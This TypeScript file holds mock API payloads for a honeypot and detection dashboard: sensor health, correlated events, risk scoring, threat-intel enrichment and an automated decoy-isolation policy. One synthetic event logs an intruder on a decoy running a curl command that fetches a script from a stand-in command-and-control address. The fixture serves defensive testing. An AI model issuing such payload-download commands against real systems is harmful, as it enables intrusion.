/**
 * Mock API payloads mirroring `crates/phantom-api-contracts/mocks/*.json`,
 * extended with Zeek, Sysmon, MISP enrichment, and Arkime PCAP references
 * for standalone mock-mode development and integration tests.
 */
import type {
  AssetRelationshipDto,
  AuditRecordDto,
  CanonicalEventDto,
  DashboardOverviewDto,
  EnrichmentDto,
  EnvironmentStateDto,
  InvestigationGraphDto,
  InvestigationSummaryDto,
  MeDto,
  NotificationDto,
  PcapRefDto,
  PolicyDto,
  PolicyExecutionDto,
  RiskAssessmentDto,
  SensorHealthRecordDto,
  SensorSummaryDto,
  SessionSummaryDto,
} from '../dto';

export const MOCK_INVESTIGATION_ID = 'inv_01JF0000000000000000000001';
export const MOCK_DECOY_ASSET_ID = 'ast_01JF0000000000000000000001';
export const MOCK_HOST_ASSET_ID = 'ast_01JF0000000000000000000002';

export const mockAnalystUser: MeDto = {
  id: 'usr_01JF0000000000000000000002',
  username: 'amirtha',
  role: 'admin',
};

export const mockSensors: SensorSummaryDto[] = [
  {
    id: 'blackspider-01',
    kind: 'blackspider',
    instance_name: 'blackspider on lab-gw',
    adapter_version: '0.1.0',
    status: 'ok',
    last_event_at: '2026-12-04T06:00:43Z',
    last_health_at: '2026-12-04T06:01:00Z',
  },
  {
    id: 'suricata-01',
    kind: 'suricata',
    instance_name: 'suricata on lab-gw',
    adapter_version: '0.1.0',
    status: 'ok',
    last_event_at: '2026-12-04T06:00:42Z',
    last_health_at: '2026-12-04T06:01:00Z',
  },
  {
    id: 'zeek-01',
    kind: 'zeek',
    instance_name: 'zeek on br-honeynet',
    adapter_version: '0.1.0',
    status: 'degraded',
    last_event_at: '2026-12-04T06:00:42Z',
    last_health_at: '2026-12-04T06:01:00Z',
  },
  {
    id: 'sysmon-01',
    kind: 'sysmon',
    instance_name: 'sysmonforlinux on lab-app-01',
    adapter_version: '0.1.0',
    status: 'ok',
    last_event_at: '2026-12-04T06:00:44Z',
    last_health_at: '2026-12-04T06:01:00Z',
  },
  {
    id: 'wazuh-01',
    kind: 'wazuh',
    instance_name: 'wazuh on lab-gw',
    adapter_version: '0.1.0',
    status: 'unknown',
    last_event_at: '2026-12-04T05:00:00Z',
    last_health_at: '2026-12-04T06:01:00Z',
  },
];

export const mockSensorHealthRecords: Record<string, SensorHealthRecordDto[]> = {
  'zeek-01': [
    {
      sensor_id: 'zeek-01',
      observed_at: '2026-12-04T06:01:00Z',
      status: 'degraded',
      last_event_at: '2026-12-04T06:00:42Z',
      capture_drops: 1312,
      details: { reason: 'capture drops above 1%', percent_lost: 1.4 },
    },
  ],
};

export const mockEvents: CanonicalEventDto[] = [
  {
    id: 'evt_01JF0000000000000000000001',
    schema_version: '1.0',
    timestamp: '2026-12-04T06:00:00Z',
    source_time_raw: '2026-12-04T06:00:00+00:00',
    ingested_at: '2026-12-04T06:00:01Z',
    source: { sensor: 'blackspider', sensor_id: 'blackspider-01' },
    event_type: 'auth_attempt',
    evidence_type: 'observed',
    asset_id: MOCK_DECOY_ASSET_ID,
    session_id: 's-7f3a',
    network: { src_ip: '203.0.113.50', dst_port: 22, proto: 'tcp' },
    data: { username: 'admin', auth_result: 'success' },
    provenance: {
      raw_event_ref: 'raw_01JF0000000000000000000001',
      adapter_version: '0.1.0',
      source_file: '/var/log/phantom/blackspider.jsonl',
      source_offset: 512,
      dedup_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000001',
    },
  },
  {
    id: 'evt_01JF0000000000000000000002',
    schema_version: '1.0',
    timestamp: '2026-12-04T06:00:40Z',
    source_time_raw: '2026-12-04T06:00:40+00:00',
    ingested_at: '2026-12-04T06:00:41Z',
    source: { sensor: 'blackspider', sensor_id: 'blackspider-01' },
    event_type: 'command_observation',
    evidence_type: 'observed',
    asset_id: MOCK_DECOY_ASSET_ID,
    session_id: 's-7f3a',
    command_id: 's-7f3a-c1',
    data: { command: 'curl -s https://198.51.100.7/x.sh' },
    provenance: {
      raw_event_ref: 'raw_01JF0000000000000000000002',
      adapter_version: '0.1.0',
      source_file: '/var/log/phantom/blackspider.jsonl',
      source_offset: 1024,
      dedup_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000002',
    },
  },
  {
    id: 'evt_01JF0000000000000000000003',
    schema_version: '1.0',
    timestamp: '2026-12-04T06:00:41Z',
    source_time_raw: '2026-12-04T06:00:41+00:00',
    ingested_at: '2026-12-04T06:00:42Z',
    source: { sensor: 'blackspider', sensor_id: 'blackspider-01' },
    event_type: 'network_attempt',
    evidence_type: 'observed',
    asset_id: MOCK_DECOY_ASSET_ID,
    session_id: 's-7f3a',
    command_id: 's-7f3a-c1',
    network: { dst_ip: '198.51.100.7', dst_port: 443, proto: 'tcp' },
    data: { blocked: true },
    quality: { trace_truncated: true },
    provenance: {
      raw_event_ref: 'raw_01JF0000000000000000000003',
      adapter_version: '0.1.0',
      source_file: '/var/log/phantom/blackspider.jsonl',
      source_offset: 1536,
      dedup_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000003',
    },
  },
  {
    id: 'evt_01JF0000000000000000000004',
    schema_version: '1.0',
    timestamp: '2026-12-04T06:00:42Z',
    source_time_raw: '2026-12-04T06:00:42+00:00',
    ingested_at: '2026-12-04T06:00:43Z',
    source: { sensor: 'suricata', sensor_id: 'suricata-01' },
    event_type: 'ids_alert',
    evidence_type: 'observed',
    network: {
      src_ip: '10.20.0.11',
      src_port: 51544,
      dst_ip: '198.51.100.7',
      dst_port: 443,
      proto: 'tcp',
      community_id: '1:LQU9qZlK+B5F3KDmev6m5PMibrg=',
    },
    rule: {
      id: '9000101',
      name: 'PHANTOM lab egress to unapproved destination',
      severity: '2',
    },
    data: {},
    provenance: {
      raw_event_ref: 'raw_01JF0000000000000000000004',
      adapter_version: '0.1.0',
      source_file: '/var/log/phantom/suricata.jsonl',
      source_offset: 2048,
      dedup_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000004',
    },
  },
  {
    id: 'evt_01JF0000000000000000000005',
    schema_version: '1.0',
    timestamp: '2026-12-04T06:00:42Z',
    source_time_raw: '2026-12-04T06:00:42.120Z',
    ingested_at: '2026-12-04T06:00:43Z',
    source: { sensor: 'zeek', sensor_id: 'zeek-01' },
    event_type: 'network_flow',
    evidence_type: 'observed',
    network: {
      src_ip: '10.20.0.11',
      src_port: 51544,
      dst_ip: '198.51.100.7',
      dst_port: 443,
      proto: 'tcp',
      community_id: '1:LQU9qZlK+B5F3KDmev6m5PMibrg=',
    },
    data: {
      uid: 'CHhAzj1401928374',
      conn_state: 'S0',
      duration: 0.42,
      orig_bytes: 180,
      resp_bytes: 0,
    },
    provenance: {
      raw_event_ref: 'raw_01JF0000000000000000000005',
      adapter_version: '0.1.0',
      source_file: '/logs/conn.log',
      source_offset: 2560,
      dedup_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000005',
    },
  },
  {
    id: 'evt_01JF0000000000000000000006',
    schema_version: '1.0',
    timestamp: '2026-12-04T06:00:43Z',
    source_time_raw: '2026-12-04T06:00:43+00:00',
    ingested_at: '2026-12-04T06:00:44Z',
    source: { sensor: 'blackspider', sensor_id: 'blackspider-01' },
    event_type: 'tactic_prediction',
    evidence_type: 'predicted',
    asset_id: MOCK_DECOY_ASSET_ID,
    session_id: 's-7f3a',
    data: { tactic: 'command-and-control', probability: 0.62 },
    provenance: {
      raw_event_ref: 'raw_01JF0000000000000000000006',
      adapter_version: '0.1.0',
      source_file: '/var/log/phantom/blackspider.jsonl',
      source_offset: 3072,
      dedup_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000006',
    },
  },
  {
    id: 'evt_01JF0000000000000000000007',
    schema_version: '1.0',
    timestamp: '2026-12-04T06:00:44Z',
    source_time_raw: '2026-12-04 06:00:44.000',
    ingested_at: '2026-12-04T06:00:45Z',
    source: { sensor: 'sysmon', sensor_id: 'sysmon-01' },
    event_type: 'process_start',
    evidence_type: 'observed',
    asset_id: MOCK_HOST_ASSET_ID,
    process: {
      pid: 4120,
      name: 'curl',
      exe: '/usr/bin/curl',
      cmdline: 'curl -m 3 https://198.51.100.7/health',
      guid: '{a1b2c3d4-0001-0001-0001-000000004120}',
    },
    data: {
      event_id: 1,
      computer: 'lab-app-01',
      user: 'svc-app',
      parent_process_guid: '{a1b2c3d4-0001-0001-0001-000000000900}',
    },
    provenance: {
      raw_event_ref: 'raw_01JF0000000000000000000007',
      adapter_version: '0.1.0',
      source_file: '/var/log/phantom/sysmon.jsonl',
      source_offset: 3584,
      dedup_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000007',
    },
  },
];

export const mockInvestigationSummary: InvestigationSummaryDto = {
  id: MOCK_INVESTIGATION_ID,
  title: 'blackspider session s-7f3a',
  status: 'open',
  preserved: false,
  created_at: '2026-12-04T06:00:01Z',
  updated_at: '2026-12-04T06:00:45Z',
  event_count: mockEvents.length,
  risk_score: 32.0,
  risk_level: 'medium',
  confidence: 0.75,
};

export const mockDashboardOverview: DashboardOverviewDto = {
  events_last_24h: mockEvents.length,
  quarantined_last_24h: 1,
  open_investigations: 1,
  actions_last_24h: 1,
  sensors: mockSensors,
  active_investigations: [mockInvestigationSummary],
};

export const mockInvestigationGraph: InvestigationGraphDto = {
  nodes: [
    { id: `asset:${MOCK_DECOY_ASSET_ID}`, kind: 'asset', label: MOCK_DECOY_ASSET_ID },
    {
      id: 'evt_01JF0000000000000000000001',
      kind: 'event',
      label: 'auth_attempt',
      evidence_type: 'observed',
      event_type: 'auth_attempt',
    },
    {
      id: 'evt_01JF0000000000000000000002',
      kind: 'event',
      label: 'command_observation: curl -s https://198.51.100.7/x.sh',
      evidence_type: 'observed',
      event_type: 'command_observation',
    },
    {
      id: 'evt_01JF0000000000000000000003',
      kind: 'event',
      label: 'network_attempt: 198.51.100.7:443',
      evidence_type: 'observed',
      event_type: 'network_attempt',
    },
    {
      id: 'evt_01JF0000000000000000000004',
      kind: 'event',
      label: 'ids_alert: PHANTOM lab egress to unapproved destination',
      evidence_type: 'observed',
      event_type: 'ids_alert',
    },
    {
      id: 'evt_01JF0000000000000000000005',
      kind: 'event',
      label: 'network_flow: 198.51.100.7:443',
      evidence_type: 'observed',
      event_type: 'network_flow',
    },
    {
      id: 'evt_01JF0000000000000000000006',
      kind: 'event',
      label: 'tactic_prediction',
      evidence_type: 'predicted',
      event_type: 'tactic_prediction',
    },
    { id: 'sensor:blackspider-01', kind: 'sensor', label: 'blackspider-01 (blackspider)' },
    { id: 'sensor:suricata-01', kind: 'sensor', label: 'suricata-01 (suricata)' },
    { id: 'sensor:zeek-01', kind: 'sensor', label: 'zeek-01 (zeek)' },
    { id: 'session:blackspider:s-7f3a', kind: 'session', label: 'session s-7f3a' },
  ],
  edges: [
    {
      id: 'evt_01JF0000000000000000000001->sensor:blackspider-01:OBSERVED_BY',
      source: 'evt_01JF0000000000000000000001',
      target: 'sensor:blackspider-01',
      relation: 'OBSERVED_BY',
      method: 'structural',
      supporting_event_ids: ['evt_01JF0000000000000000000001'],
    },
    {
      id: 'evt_01JF0000000000000000000001->session:blackspider:s-7f3a:BELONGS_TO',
      source: 'evt_01JF0000000000000000000001',
      target: 'session:blackspider:s-7f3a',
      relation: 'BELONGS_TO',
      method: 'structural',
      supporting_event_ids: ['evt_01JF0000000000000000000001'],
    },
    {
      id: 'evt_01JF0000000000000000000002->sensor:blackspider-01:OBSERVED_BY',
      source: 'evt_01JF0000000000000000000002',
      target: 'sensor:blackspider-01',
      relation: 'OBSERVED_BY',
      method: 'structural',
      supporting_event_ids: ['evt_01JF0000000000000000000002'],
    },
    {
      id: 'evt_01JF0000000000000000000003->sensor:blackspider-01:OBSERVED_BY',
      source: 'evt_01JF0000000000000000000003',
      target: 'sensor:blackspider-01',
      relation: 'OBSERVED_BY',
      method: 'structural',
      supporting_event_ids: ['evt_01JF0000000000000000000003'],
    },
    {
      id: 'evt_01JF0000000000000000000004->sensor:suricata-01:OBSERVED_BY',
      source: 'evt_01JF0000000000000000000004',
      target: 'sensor:suricata-01',
      relation: 'OBSERVED_BY',
      method: 'structural',
      supporting_event_ids: ['evt_01JF0000000000000000000004'],
    },
    {
      id: 'evt_01JF0000000000000000000005->sensor:zeek-01:OBSERVED_BY',
      source: 'evt_01JF0000000000000000000005',
      target: 'sensor:zeek-01',
      relation: 'OBSERVED_BY',
      method: 'structural',
      supporting_event_ids: ['evt_01JF0000000000000000000005'],
    },
    {
      id: 'evt_01JF0000000000000000000006->session:blackspider:s-7f3a:PREDICTS',
      source: 'evt_01JF0000000000000000000006',
      target: 'session:blackspider:s-7f3a',
      relation: 'PREDICTS',
      method: 'structural',
      supporting_event_ids: ['evt_01JF0000000000000000000006'],
    },
    {
      id: 'lnk_01JF0000000000000000000001',
      source: 'evt_01JF0000000000000000000002',
      target: 'evt_01JF0000000000000000000003',
      relation: 'CORRELATED_WITH',
      method: 'same_command',
      confidence: 0.98,
      supporting_event_ids: [
        'evt_01JF0000000000000000000002',
        'evt_01JF0000000000000000000003',
      ],
    },
    {
      id: 'lnk_01JF0000000000000000000002',
      source: 'evt_01JF0000000000000000000003',
      target: 'evt_01JF0000000000000000000004',
      relation: 'CORRELATED_WITH',
      method: 'destination_time_window',
      confidence: 0.5,
      supporting_event_ids: [
        'evt_01JF0000000000000000000003',
        'evt_01JF0000000000000000000004',
      ],
      limitations:
        'matched on destination address, port and a time window; no source port or flow ID confirms it',
    },
    {
      id: 'lnk_01JF0000000000000000000003',
      source: 'evt_01JF0000000000000000000004',
      target: 'evt_01JF0000000000000000000005',
      relation: 'CORRELATED_WITH',
      method: 'community_id',
      confidence: 0.95,
      supporting_event_ids: [
        'evt_01JF0000000000000000000004',
        'evt_01JF0000000000000000000005',
      ],
    },
    {
      id: `session:blackspider:s-7f3a->asset:${MOCK_DECOY_ASSET_ID}:INTERACTED_WITH`,
      source: 'session:blackspider:s-7f3a',
      target: `asset:${MOCK_DECOY_ASSET_ID}`,
      relation: 'INTERACTED_WITH',
      method: 'structural',
      supporting_event_ids: [
        'evt_01JF0000000000000000000001',
        'evt_01JF0000000000000000000002',
        'evt_01JF0000000000000000000003',
        'evt_01JF0000000000000000000006',
      ],
    },
  ],
};

export const mockRiskAssessment: RiskAssessmentDto = {
  id: 'rsk_01JF0000000000000000000001',
  investigation_id: MOCK_INVESTIGATION_ID,
  score: 32.0,
  level: 'medium',
  confidence: 0.75,
  confidence_tier: 'moderate',
  rules_version: 'risk-rules-0.1.0',
  contributions: [
    {
      rule_id: 'R-AUTH-SUCCESS',
      description: 'Successful login to a decoy',
      weight: 10.0,
      evidence_value: 1.0,
      points: 10.0,
      event_ids: ['evt_01JF0000000000000000000001'],
    },
    {
      rule_id: 'R-COMMANDS',
      description: 'Commands executed in a decoy (up to 5 counted)',
      weight: 2.0,
      evidence_value: 1.0,
      points: 2.0,
      event_ids: ['evt_01JF0000000000000000000002'],
    },
    {
      rule_id: 'R-OUTBOUND',
      description: 'Outbound connection attempted from the lab (blocked or not)',
      weight: 15.0,
      evidence_value: 1.0,
      points: 15.0,
      event_ids: ['evt_01JF0000000000000000000003'],
    },
    {
      rule_id: 'R-IDS',
      description: 'Network signature alerts (distinct signatures, up to 3)',
      weight: 5.0,
      evidence_value: 1.0,
      points: 5.0,
      event_ids: ['evt_01JF0000000000000000000004'],
    },
  ],
  confidence_factors: [
    'base 0.55 for evidence from blackspider, suricata, zeek',
    '+0.15 for independent sensor kinds',
    '+0.05 for explicit shared identifier links (community_id)',
  ],
  assessed_at: '2026-12-04T06:00:46Z',
};

export const mockEnrichmentsByEvent: Record<string, EnrichmentDto[]> = {
  evt_01JF0000000000000000000003: [
    {
      id: 'enr_01JF0000000000000000000001',
      event_id: 'evt_01JF0000000000000000000003',
      indicator: '198.51.100.7',
      indicator_type: 'ip',
      provider: 'misp',
      matched: true,
      misp_event_ids: ['misp:event:1842'],
      tags: ['tlp:amber', 'c2-staging', 'synthetic-demo'],
      looked_up_at: '2026-12-04T06:00:44Z',
      expires_at: '2026-12-11T06:00:44Z',
    },
  ],
  evt_01JF0000000000000000000004: [
    {
      id: 'enr_01JF0000000000000000000002',
      event_id: 'evt_01JF0000000000000000000004',
      indicator: '198.51.100.7',
      indicator_type: 'ip',
      provider: 'misp',
      matched: true,
      misp_event_ids: ['misp:event:1842'],
      tags: ['tlp:amber', 'c2-staging'],
      looked_up_at: '2026-12-04T06:00:44Z',
      expires_at: '2026-12-11T06:00:44Z',
    },
  ],
};

export const mockPcapByEvent: Record<string, PcapRefDto> = {
  evt_01JF0000000000000000000004: {
    community_id: '1:LQU9qZlK+B5F3KDmev6m5PMibrg=',
    start_time: '2026-12-04T05:59:42Z',
    end_time: '2026-12-04T06:01:42Z',
    arkime_node: 'lab-arkime-01',
  },
  evt_01JF0000000000000000000005: {
    community_id: '1:LQU9qZlK+B5F3KDmev6m5PMibrg=',
    start_time: '2026-12-04T05:59:42Z',
    end_time: '2026-12-04T06:01:42Z',
    arkime_node: 'lab-arkime-01',
  },
};

export const mockEnvironmentState: EnvironmentStateDto = {
  assets: [
    {
      id: MOCK_DECOY_ASSET_ID,
      org_id: 'org_01JF0000000000000000000001',
      kind: 'decoy',
      name: 'web01 (decoy)',
      address: '10.20.0.11',
      profile: 'ubuntu-web',
      state: 'active',
      synthetic: true,
    },
    {
      id: MOCK_HOST_ASSET_ID,
      org_id: 'org_01JF0000000000000000000001',
      kind: 'host',
      name: 'lab-app-01',
      address: '10.20.0.21',
      profile: 'sysmon-host',
      state: 'active',
      synthetic: true,
    },
  ],
  firewall: [
    {
      asset_id: MOCK_DECOY_ASSET_ID,
      profile_id: 'isolate-host',
      profile_version: 1,
      applied_by_execution_id: 'exe_01JF0000000000000000000001',
      verified_at: '2026-12-04T06:00:49Z',
      verification: { default_outgoing: 'deny', telemetry_open: true },
    },
  ],
};

export const mockAssetRelationships: AssetRelationshipDto[] = [
  {
    id: 'rel_01JF0000000000000000000001',
    from_asset_id: MOCK_DECOY_ASSET_ID,
    to_asset_id: MOCK_HOST_ASSET_ID,
    kind: 'ISOLATED_FROM_LAN',
    created_at: '2026-12-04T06:00:00Z',
  },
];

export const mockSessions: SessionSummaryDto[] = [
  {
    id: 'ses_01JF0000000000000000000001',
    sensor_id: 'blackspider-01',
    external_session_id: 's-7f3a',
    src_ip: '203.0.113.50',
    started_at: '2026-12-04T06:00:00Z',
    ended_at: '2026-12-04T06:00:43Z',
    asset_id: MOCK_DECOY_ASSET_ID,
    event_count: 4,
  },
];

export const mockPolicies: PolicyDto[] = [
  {
    id: 'pol_01JF0000000000000000000001',
    version: 1,
    name: 'Isolate decoy on medium risk',
    condition: {
      min_risk_level: 'medium',
      min_confidence: 0.7,
      requires_event_types: [],
    },
    action: {
      type: 'apply_firewall_profile',
      target: { type: 'investigation_asset' },
      profile_id: 'isolate-host',
      profile_version: 1,
    },
    cooldown_secs: 300,
    max_executions: 3,
    enabled: true,
    created_by: 'usr_01JF0000000000000000000001',
    created_at: '2026-12-03T06:00:00Z',
  },
];

export const mockExecutions: PolicyExecutionDto[] = [
  {
    id: 'exe_01JF0000000000000000000001',
    policy_id: 'pol_01JF0000000000000000000001',
    policy_version: 1,
    investigation_id: MOCK_INVESTIGATION_ID,
    idempotency_key: 'sha256:0000000000000000000000000000000000000000000000000000000000000001',
    trigger_event_ids: [
      'evt_01JF0000000000000000000003',
      'evt_01JF0000000000000000000004',
    ],
    action: {
      type: 'apply_firewall_profile',
      asset_id: MOCK_DECOY_ASSET_ID,
      profile_id: 'isolate-host',
      profile_version: 1,
    },
    status: 'success',
    safety_result: {
      checks: [
        {
          name: 'global_rate_limit',
          passed: true,
          detail: '0 executions in the last minute (limit 5)',
        },
        {
          name: 'target_synthetic',
          passed: true,
          detail: `${MOCK_DECOY_ASSET_ID} synthetic=true`,
        },
      ],
    },
    verification_result: {
      result: 'confirmed',
      detail: { default_outgoing: 'deny' },
    },
    started_at: '2026-12-04T06:00:47Z',
    finished_at: '2026-12-04T06:00:49Z',
  },
];

export const mockAuditRecords: AuditRecordDto[] = [
  {
    id: 'aud_01JF0000000000000000000001',
    at: '2026-12-04T06:00:47Z',
    actor: 'system:controller',
    action: 'execution.started',
    target: 'exe_01JF0000000000000000000001',
    details: {
      policy_id: 'pol_01JF0000000000000000000001',
      investigation_id: MOCK_INVESTIGATION_ID,
    },
  },
];

export const mockNotifications: NotificationDto[] = [
  {
    seq: 1841,
    type: 'evidence.linked',
    ref: {
      investigation_id: MOCK_INVESTIGATION_ID,
      link_id: 'lnk_01JF0000000000000000000002',
    },
    at: '2026-12-04T06:00:45Z',
  },
  {
    seq: 1842,
    type: 'risk.updated',
    ref: { investigation_id: MOCK_INVESTIGATION_ID },
    at: '2026-12-04T06:00:46Z',
  },
  {
    seq: 1843,
    type: 'action.completed',
    ref: { execution_id: 'exe_01JF0000000000000000000001' },
    at: '2026-12-04T06:00:49Z',
  },
];
